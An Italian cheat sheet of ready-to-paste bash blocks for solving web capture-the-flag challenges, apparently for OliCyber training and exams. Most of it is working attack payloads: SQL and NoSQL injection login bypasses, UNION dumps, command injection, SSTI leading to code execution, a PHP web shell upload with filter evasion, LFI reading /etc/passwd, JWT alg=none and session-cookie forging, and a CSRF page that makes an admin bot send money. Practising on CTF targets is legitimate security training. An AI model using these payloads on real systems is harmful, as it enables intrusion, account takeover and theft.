# Ricettario Web — copia & incolla (CySec P1)

**Come si usa.** Tu sei il solver: imposti l'URL una volta, poi per ogni tipologia **incolli il
blocco** nel terminale. Se compare `flag{...}` hai finito; altrimenti passi alla tipologia dopo.
I blocchi contengono **solo comandi** (paste pulito e veloce): spiegazioni e cosa adattare stanno
nel testo *sopra* ogni blocco. Ogni blocco finisce con `grep -aoE 'flag\{[^}]*\}'` (se non stampa
nulla, non è quella tipologia). Flag di `curl`: `-s` silenzia, `-k` ignora TLS, `-i` include gli
header.

**Imposta l'URL** una volta. Può essere **qualsiasi** indirizzo: un IP:porta, un host,
`localhost` dopo un tunnel. All'esame NON sarà il dominio `challs.olicyber.it` (quello è la
piattaforma di allenamento online): sarà tipo `http://10.0.0.5:8080`. Tutti i blocchi funzionano
identici, basta che `U` sia giusto.

```bash
U=http://IP:PORTA
```

**Se non raggiungi il sito** (challenge in container/VM headless). Verifica prima:

```bash
curl -i "$U/" | head -1
```

Se dà `200`/`3xx`/`4xx` sei a posto. Se dà errore o niente, di solito il sito è legato a
`localhost` **dentro** il container. Due vie (entrambe semplici):

```bash
ssh utente@IP_container
```

Sei dentro: imposti `U=http://localhost:PORTA` e incolli i blocchi lì. Non sai la porta? `ss -tlnp`
(oppure `sudo ss -tlnp`) elenca le porte in ascolto. In alternativa, **tunnel** dal tuo desktop:

```bash
ssh -L 8080:localhost:80 utente@IP_container
```

e poi dal desktop usi `U=http://localhost:8080`. Il solver e i blocchi ignorano già il TLS, quindi
un certificato self-signed (`https://`) non è un problema.

---

## Passo 0 — se la challenge ha un ALLEGATO (sorgente), leggilo PRIMA

Molte challenge web danno in allegato il sorgente dell'app. Leggerlo è **analisi
statica, non IA** (è lecito) e ti fa passare da *indovinare* a *sapere*:

```bash
./solver source PERCORSO_ALLEGATO   # zip / tar / cartella / file
```

Estrae (solo regex, legge lo zip in memoria, non esegue nulla): **flag** in chiaro o
dov'è letta, **SECRET_KEY/JWT** (→ forgi il token), **schema PoW** (endswith/startswith),
**rotte** e **nomi esatti dei campi**, **sink** pericolosi (SQL concatenato, `os.system`,
`pickle`, `render_template_string`), e la **condizione che assegna la flag**. Poi ti dice
quale attacco lanciare con quali parametri. Fai questo prima del triage black-box.

## Il metodo in 4 passi (leggi questo per primo)

1. **Apri la challenge**, copia lo slug dall'URL (è la parte prima di `.challs.olicyber.it`) e
   incolla il comando `U=...` qui sopra con quello slug.
2. **Incolla il blocco Triage (§0).** Guarda cosa risponde e cerca UN indizio: un cookie? un form
   di login? dei campi `hidden`? un parametro nell'URL? un form di upload?
3. **Scegli la tipologia** con la tabella del Triage e apri la sua sezione (§1–§13).
4. **Incolla il blocco della tipologia.** Se stampa `flag{...}` hai finito. Se non stampa nulla:
   adatta le variabili indicate sopra il blocco (`L`, `A`, `P`, `F`...) guardando il form nel
   Triage, oppure prova la tipologia successiva.

> Regola d'oro: **l'indizio lo trovi nel Triage, non a intuito.** Un form `method="post"` con
> username/password → §3. Un `Set-Cookie` o un gioco coi cookie → §2. Campi `hidden` con prezzo/id
> → §5. Un parametro tipo `?page=` → §6. E così via.

## 3 esempi completi (dall'apertura alla flag)

### Esempio A — tipo "cookie" (§2)

**Passo 1 — Triage.** Imposti `U=http://click-me.challs.olicyber.it` e incolli il Triage. Vedi:

> `<title>Shark Bait's Cookie Clicker Game!</title>` … un gioco che conta i **cookie**.

**Capisco:** è un gioco sui cookie → tipologia **Cookie (§2)**.

**Passo 2 — incolli il blocco §2.** Prova valori alti su nomi di cookie comuni. Stampa:

> `flag{n3v3r_tru5t_c00k1e5}`  ✅

### Esempio B — tipo "login" (§3)

**Passo 1 — Triage.** `U=http://basic-sqli.challs.olicyber.it`. Vedi:

> `<form method="post" ...>` con `name="username"` e un campo `Password`.

**Capisco:** form di login → provo il **Login bypass (§3)**. Qui l'endpoint è la home, quindi
lascio `L="$U/"`.

**Passo 2 — incolli il blocco §3.** La risposta diventa:

> `Hello Admin ... flag{y0u_sh0uld_u53_pr3p4r3d_st4t3m3nt5}`  ✅

### Esempio C — tipo "negozio/prezzi" (§5)

**Passo 1 — Triage.** `U=http://shops.challs.olicyber.it`. Vedi più volte:

> `<form action="buy.php">` con `name="id" value="0"` e `name="costo" value="10"` (campi **hidden**).

**Capisco:** campi hidden prezzo/id → tipologia **Tampering (§5)**. L'`action` è `buy.php`, quindi
imposto `A="$U/buy.php"`; provo l'oggetto `id=2` (quello "premium") col prezzo a 0.

**Passo 2 — incolli il blocco §5.** Stampa:

> `flag{gr4zi3_p3r_l_4cqu1st0}`  ✅

## Se NON esce la flag — checklist

- **Istanza accesa?** `curl -i "$U/"` deve dare `200`. Se dà errore o niente, prova `https://`
  invece di `http://`, o ricontrolla lo slug.
- **Tipologia giusta?** Rileggi l'output del Triage e la tabella: forse è un'altra sezione.
- **Variabile da adattare?** Guarda nel Triage l'`action="..."` del form (→ `L`/`A`/`F`) e i
  `name="..."` dei campi (→ `P`). Mettili nella variabile `# <-- adatta` indicata sopra il blocco.
- **Più varianti:** i blocchi provano già più payload; se nessuno funziona, passa alla tipologia
  successiva della tabella.

### Classi NON auto-risolvibili (il solver automatizza il massimo + ricetta meccanica)

Quando l'automatico non trova la flag e la pista in cima è **"Logica di business / gate"**, sei
in una classe che nessun tool non-IA chiude da solo. Il solver automatizza ciò che può e stampa
una ricetta numerata; qui i passi meccanici copia-incolla.

**Logica importi** (bank/shop/voting): il solver prova già negativo/zero/overflow/race e stampa la
risposta del server per ognuno. Se blocca il bonifico **a te stesso**, registra un 2° conto e manda
a quello un importo **negativo** (spesso accredita il mittente):

```bash
curl -s -c m.jar "$U/signup" --data-urlencode 'username=mule' --data-urlencode 'password=pw1234'
curl -s -c m.jar "$U/login"  --data-urlencode 'username=mule' --data-urlencode 'password=pw1234'
curl -s -b m.jar "$U/sendmoney" --data-urlencode 'to=IL_TUO_UTENTE' --data-urlencode 'amount=-1000' --data-urlencode 'description=x'
```

Race/doppia spesa: `./solver race '<url-form>'`.

**Gate Proof-of-Work** (devi risolverlo prima di inviare il form): il solver riconosce `sha256`
(nonce che *finisce*/*inizia* col prefisso, o hashcash) e lo risolve dal vivo. A mano, col prefisso
di N hex che la pagina mostra:

```bash
PFX=abcde   # <-- il prefisso mostrato (cambia ogni volta: rileggilo)
python3 -c "import hashlib,itertools
for n in itertools.count():
    if hashlib.sha256(str(n).encode()).hexdigest().endswith('$PFX'): print(n); break"
```

**OOB "un bot (admin) apre il tuo link"**: serve un tuo host che il bot raggiunga **in http** — se
la challenge è `http://`, una pagina `https://` (tunnel) che posta verso http è **bloccata dal
browser (mixed content)**. La CSRF (non la CSP) è la via: il bot è loggato, la tua pagina gli fa
fare un'azione sensibile (bonifico) verso di te.

*Nel LAB* (tu e il bot sulla stessa rete) — 3 passi:

```bash
# 1) pagina CSRF (metti CHALLENGE e il TUO utente). Prova piu' importi: il primo <= saldo passa.
cat > index.html <<'EOF'
<script>for (const a of [1000000,100000,10000,1000,100])
  fetch("http://CHALLENGE/sendmoney",{method:"POST",mode:"no-cors",credentials:"include",
    headers:{"Content-Type":"application/x-www-form-urlencoded"},
    body:"to=IL_TUO_UTENTE&amount="+a+"&description=cv"});</script>
EOF
# 2) servila in http sul tuo IP di rete
python3 -m http.server 8000
# 3) (altro terminale) login + POW + invio URL, tutto in uno:
./solver oob 'http://CHALLENGE/' http://TUO_IP_LAN:8000/
```

Quando il bot apre il link esegue il bonifico → ricontrolli il tuo saldo: la flag è lì.
*Da casa* (dietro NAT) serve una **VPS** che serva lo stesso `index.html` **in http**; stesso
`./solver oob` con l'URL http della VPS. Un tunnel **https** non va (mixed content).

---

## 0. Triage — incolla sempre questo per primo

Scarica home+header, sorgenti/backup e file nascosti, salva in `/tmp/triage.txt` e cerca subito la
flag; poi elenca metodi HTTP, cookie, form, parametri e commenti trovati.

```bash
{ curl -sik "$U/"; for p in '?source' '?s' '?source=1' 'index.phps' 'index.php.bak' 'index.php~' 'robots.txt' 'sitemap.xml' '.git/HEAD' 'flag' 'flag.txt' 'backup.zip'; do echo "== /$p =="; curl -sk "$U/$p"; echo; done; } | tee /tmp/triage.txt | grep -aoE 'flag\{[^}]*\}'
curl -sik -X OPTIONS "$U/" | grep -i '^allow'
grep -aoiE "set-cookie:[^;]*|<form[^>]*>|name=\"[a-z_]+\"|action=\"[^\"]*\"|<!--.*-->" /tmp/triage.txt | sort -u
```

In base a cosa hai visto, vai alla tipologia:

| Visto nel triage | Vai a |
|---|---|
| flag/indizio negli header, metodo strano | §1 |
| `Set-Cookie` (ruolo, numero, base64) | §2 |
| form di login | §3 |
| `UNION`/errore SQL / dump | §4 |
| campi `hidden` prezzo/ruolo | §5 |
| parametro che sembra un file | §6 |
| parametro che finisce in shell | §7 |
| `{{...}}` riflesso / template | §8 |
| form di upload | §9 |
| `/api/...` o `?id=`/`?token=` | §10 |
| `.git/HEAD` risponde | §11 |
| `eyJ...` (JWT) o cookie `--<hmac>` | §12 |
| risposta più lenta coi caratteri giusti | §13 |

---

## 1. Info nascosta (header / sorgente / robots / metodi)

**Quando:** flag o indizi fuori dalla pagina visibile (header, metodi, sorgente, robots).

```bash
curl -sik "$U/" | grep -aoE 'flag\{[^}]*\}'
for m in FLAG DEBUG PUT OPTIONS TRACE; do curl -sik -X $m "$U/"; done | grep -aoE 'flag\{[^}]*\}'
curl -sik "$U/robots.txt"; curl -sk "$U/?source"; curl -sk "$U/?s"
```

## 2. Cookie / sessione

**Quando:** c'è un `Set-Cookie` con un ruolo, un numero o del base64. Il primo comando mostra il
cookie; il secondo prova valori comuni su nomi comuni.

```bash
curl -sik "$U/" | grep -i set-cookie
for n in role admin is_admin user cookies session account premium level auth; do for v in admin true 1 0 999999 99999999; do curl -sk -H "Cookie: $n=$v" "$U/"; done; done | grep -aoE 'flag\{[^}]*\}'
```

**Cookie = base64 di un JSON** (es. `eyJ...` → `{"user":"..","admin":false}`). **Adatta:** `C` =
valore attuale del cookie; nel 4° comando il nome del cookie (`session`) e il campo da manomettere.

```bash
C='IL_COOKIE'
echo "$C" | base64 -d; echo
NEW=$(echo -n '{"admin":true}' | base64 -w0)
curl -sk -H "Cookie: session=$NEW" "$U/" | grep -aoE 'flag\{[^}]*\}'
```

## 3. Login bypass (SQLi / type juggle / NoSQL / magic hash)

**Quando:** c'è un form di login. **Adatta:** `L` = endpoint del login (spesso `/` o `/login.php`,
lo vedi dall'`action` nel triage).

```bash
L="$U/"
for p in "admin'-- -" "admin'#" "' OR '1'='1'-- -" "' OR 1=1-- -" "admin') -- -"; do curl -sk --data-urlencode "username=$p" --data "password=x" "$L"; done | grep -aoE 'flag\{[^}]*\}'
curl -sk --data 'username=admin&password[]=' "$L" | grep -aoE 'flag\{[^}]*\}'
curl -sk -H 'Content-Type: application/json' --data '{"username":{"$ne":null},"password":{"$ne":null}}' "$L" | grep -aoE 'flag\{[^}]*\}'
```

**Magic hash:** se il sorgente mostra `md5($x)==` (confronto loose), un input il cui md5 inizia per
`0e` passa. `240610708` ha md5 `0e462...`.

```bash
curl -sk --data-urlencode "password=240610708" "$L" | grep -aoE 'flag\{[^}]*\}'
```

## 4. SQLi: estrarre dati (UNION)

**Quando:** un parametro entra in una query e leggi l'output. **Adatta:** `P` = parametro
iniettabile; nei comandi UNION il numero di colonne (es. 3) e `TAB`/`COL` trovati ai passi prima.
Il 1° comando trova quante colonne ci sono.

```bash
P=id
for n in 1 2 3 4 5; do curl -sk "$U/?$P=1 ORDER BY $n-- -" | grep -qi error && { echo "col < $n"; break; }; done
curl -sk "$U/?$P=0 UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables-- -"
curl -sk "$U/?$P=0 UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='TAB'-- -"
curl -sk "$U/?$P=0 UNION SELECT 1,COL,3 FROM TAB-- -" | grep -aoE 'flag\{[^}]*\}'
```

**Blacklist** che toglie `UNION/SELECT/FROM` una volta sola → **annida** le parole:
`UNUNIONION`, `SELSELECTECT`, `FRFROMOM` (anche dentro i nomi di tabella/colonna).

## 5. Tampering (prezzo / ruolo / campi hidden)

**Quando:** un form ha campi `hidden` (prezzo, id, ruolo) o un pulsante "compra". **Adatta:** `A` =
`action` del form; `id=2` → l'id dell'oggetto che dà la flag.

```bash
A="$U/buy.php"
for f in 'costo=0' 'price=0' 'prezzo=0' 'amount=0' 'admin=1' 'role=admin' 'saldo=999999' 'is_admin=true'; do curl -sk --data "id=2&$f" "$A"; done | grep -aoE 'flag\{[^}]*\}'
```

## 6. LFI / lettura file

**Quando:** un parametro contiene un nome di file/pagina. **Adatta:** `P` = nome del parametro
(`page`, `file`, `f`, `lang`...). L'output di `php://filter` è base64: decodificalo con
`echo 'LA_STRINGA' | base64 -d` per leggere dov'è la flag.

```bash
P=page
for v in 'php://filter/convert.base64-encode/resource=index.php' '../../../../etc/passwd' '/flag' '/flag.txt' '....//....//....//etc/passwd'; do echo "== $v =="; curl -sk "$U/?$P=$v"; echo; done | grep -aiE 'flag\{|root:.*:0:0'
```

## 7. Command injection

**Quando:** un parametro finisce in un comando di sistema (ping, dns, convert...). **Adatta:** `P`
= parametro vulnerabile. Se ci sono **filtri**: spazio → `${IFS}` o `%09` (TAB); parola vietata
(`flag`) → `fl'a'g`; trova il file → `find${IFS}/${IFS}-iname${IFS}'fl*g*'`.

```bash
P=host
for s in ';cat /flag*' '|cat /flag*' '$(cat /flag*)' '`cat /flag*`' $'\ncat /flag*'; do curl -sk --data-urlencode "$P=127.0.0.1$s" "$U/"; done | grep -aoE 'flag\{[^}]*\}'
```

## 8. SSTI (template injection)

**Quando:** quello che scrivi viene "calcolato" (es. `{{7*7}}` → `49`). **Adatta:** `P` = parametro
riflesso. Se il 1° comando stampa `SSTI Jinja2`, usa il 2°; altri motori: `${7*7}`, `<%= 7*7 %>`,
`#{7*7}`.

```bash
P=name
curl -sk --data-urlencode "$P={{7*7}}" "$U/" | grep -q 49 && echo "SSTI Jinja2"
curl -sk --data-urlencode "$P={{cycler.__init__.__globals__.os.popen('cat /flag*').read()}}" "$U/" | grep -aoE 'flag\{[^}]*\}'
```

## 9. Upload → web shell (RCE)

**Quando:** puoi caricare un file. **Adatta:** `F` = `action` del form di upload. Il blocco carica
una shell PHP (anche con magic bytes + doppia estensione se filtra) e stampa il path dove è finita.

```bash
F="$U/"
echo '<?php system($_GET["c"]);?>' > /tmp/s.php
printf 'GIF89a;\n<?php system($_GET["c"]);?>' > /tmp/s.gif.php
for up in '/tmp/s.php;type=image/png' '/tmp/s.gif.php;type=image/gif'; do curl -sik -F "file=@$up" "$F" | grep -aioE '/[a-z0-9_./-]*uploads?/[a-z0-9_./-]+\.ph[a-z0-9]*'; done
```

Poi **sostituisci `<path>`** con quello stampato sopra ed esegui:

```bash
curl -sk "$U/uploads/<path>/s.php?c=cat+/flag*" | grep -aoE 'flag\{[^}]*\}'
```

## 10. IDOR / token prevedibile (API)

**Quando:** URL tipo `/api/.../<id>` o un `?token=`. Il 1° blocco scorre gli id; il 2° rigenera un
token base64 per `admin`. **Adatta:** i path `api/note`/`api/user` e l'endpoint del token.

```bash
for i in $(seq 0 30); do curl -sk "$U/api/note/$i"; curl -sk "$U/api/user/$i"; done | grep -aoE 'flag\{[^}]*\}'
```

```bash
T=$(echo -n admin | base64); curl -sk "$U/change-password.php?token=$T" | grep -aoE 'flag\{[^}]*\}'
```

## 11. .git esposto

**Quando:** `curl "$U/.git/HEAD"` risponde `ref: ...`. Il 1° comando clona e cerca la flag; se il
clone non va (niente listing), il 2° mostra gli hash dei commit da leggere a mano.

```bash
rm -rf /tmp/g && git clone "$U/.git" /tmp/g 2>/dev/null && grep -raoE 'flag\{[^}]*\}' /tmp/g
curl -sk "$U/.git/logs/HEAD"
```

## 12. JWT / cookie firmato

**Quando:** token `eyJ...` (JWT) o cookie con `--<hmac>` (Rack/Rails) / `payload.ts.sig` (Flask).

**Automatico, senza tool esterni:** il solver cracca il secret da wordlist e riforgia la
sessione (admin/ruolo) in stdlib. Se hai l'allegato, `source` passa il secret al forge:

```bash
./solver source ./allegato.zip        # pesca SECRET_KEY/secret dal sorgente
./solver cookie "$U/"                  # cracca Rack/Flask e forgia la sessione -> flag
```

A mano — **JWT** `alg=none` (firma vuota):

```bash
H=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
B=$(echo -n '{"admin":true,"user":"admin"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -sk -H "Authorization: Bearer $H.$B." "$U/" | grep -aoE 'flag\{[^}]*\}'
```

A mano — **Rack** `data--hmac` (SHA1) col secret trovato (`S`): ri-firma un payload a tua scelta.

```bash
S='secret_trovato'; D=$(printf '%s' '{"user":"admin"}' | base64 -w0)
SIG=$(printf '%s' "$D" | openssl dgst -sha1 -hmac "$S" | awk '{print $2}')
curl -sk -b "rack.session=$D--$SIG" "$U/" | grep -aoE 'flag\{[^}]*\}'
```

## 13. Timing (confronto char-by-char)

**Quando:** la risposta è più lenta quando indovini un carattere. **Adatta:** `P` = parametro,
`K` = prefisso noto. Scopre un carattere alla volta (il più lento) finché trova `}`.

```bash
P=flag; K='flag{'
for pos in $(seq 1 40); do best=''; bt=0
  for c in {a..z} {0..9} _ '}'; do
    t=$( { /usr/bin/time -p curl -so /dev/null --data-urlencode "$P=$K$c" "$U/"; } 2>&1 | awk '/real/{print $2}')
    awk "BEGIN{exit !($t>$bt)}" && { bt=$t; best=$c; }; done
  K="$K$best"; echo "$K"; [ "$best" = '}' ] && break; done
```

---

## Scenari a più passi (login / redirect / upload+LFI)

Alcune challenge non ti danno la flag dalla home: prima c'è un **login**, un **redirect**
(`302 -> /login.php`) o un flusso tipo **upload poi `?page=`**. Il solver automatico si ferma su
quel confine; tu lo superi con un **cookie jar** condiviso (`-c` lo scrive, `-b` lo riusa):

```bash
J=/tmp/c.jar; rm -f "$J"
curl -sk -c "$J" --data "username=admin&password=admin" "$U/login.php"
curl -sk -b "$J" "$U/" | grep -aoE 'flag\{[^}]*\}'
```

Sei "dentro": da qui **ri-fai il triage** sull'area autenticata (sempre con `-b "$J"`) e applichi
il blocco della tipologia che vedi, aggiungendo `-b "$J"` a ogni `curl`. Esempio upload+LFI
(`?page=` che include un file):

```bash
curl -sk -b "$J" "$U/?page=php://filter/convert.base64-encode/resource=upload.php"
curl -sk -b "$J" "$U/?page=/flag"
```

Se il login non passa, prima prova il **§3 (login bypass)** per entrare, poi riusa il jar.

## Casi che non sono un singolo paste (procedura breve)

- **Crypto lato client** (chiave/AES nel JS): apri la console (F12) e chiama la funzione della
  pagina, oppure `echo 'U2FsdGVk...' | openssl enc -aes-256-cbc -d -a -pass pass:CHIAVE -md md5`.
- **SSRF + proof-of-work**: risolvi la PoW (sha256 con N zeri), poi fai fetchare al server un URL
  interno (`http://127.0.0.1/…`, `file:///flag`).
- **Random/firma prevedibile**: se il seme è il tempo (`srand(time())`, `mt_rand`), riproduci la
  sequenza con lo stesso seme e rigenera il token.
- **Stego** (flag in un'immagine): `strings img`, `exiftool img`, `binwalk -e img`, `zsteg img.png`.
- **Simon-says / protocollo**: fai *esattamente* ciò che dice la pagina (es. `curl --data 'gabibbo=angry' "$U/"`).
- **Download a catena**: segui il token "successivo" di ogni blocco a piena velocità con un loop.

## Scenari web non coperti → genera lo scheletro (`./solver scenari`)

Se la tecnica non esce dall'analisi automatica, il solver ti crea uno **script-base guidato**
(placeholder `<<<…>>>` da sostituire + commenti `# >>>` che spiegano i passi): lo adatti e lo lanci
subito, senza dipendere da tool esterni. Da TUI: menu principale → **3** (SCENARI); da shell:
`./solver scenari` (lista) poi `./solver scenari <n>`.

| # | Scenario | Quando |
|---|----------|--------|
| 1 | Richiesta web su misura | replay/tamper di una richiesta qualsiasi (metodo, header, cookie, body) |
| 2 | XXE | l'endpoint accetta XML → leggi `/etc/passwd`, `/flag`, sorgenti |
| 3 | SSRF out-of-band | un parametro fa scaricare al server un URL che gli dai tu |
| 4 | GraphQL | introspection dello schema + dump dei campi |
| 5 | SQLi blind | estrazione char-by-char (boolean/time) con oracolo da adattare |
| 6 | Race condition | stessa azione in parallelo (doppio riscatto, voto multiplo) |
| 7 | CSRF / OOB (bot admin apre il tuo link) | pagina che fa agire il bot verso di te + ricetta lab |
| 8 | Deserializzazione | placeholder richiesta + guida alla gadget chain |
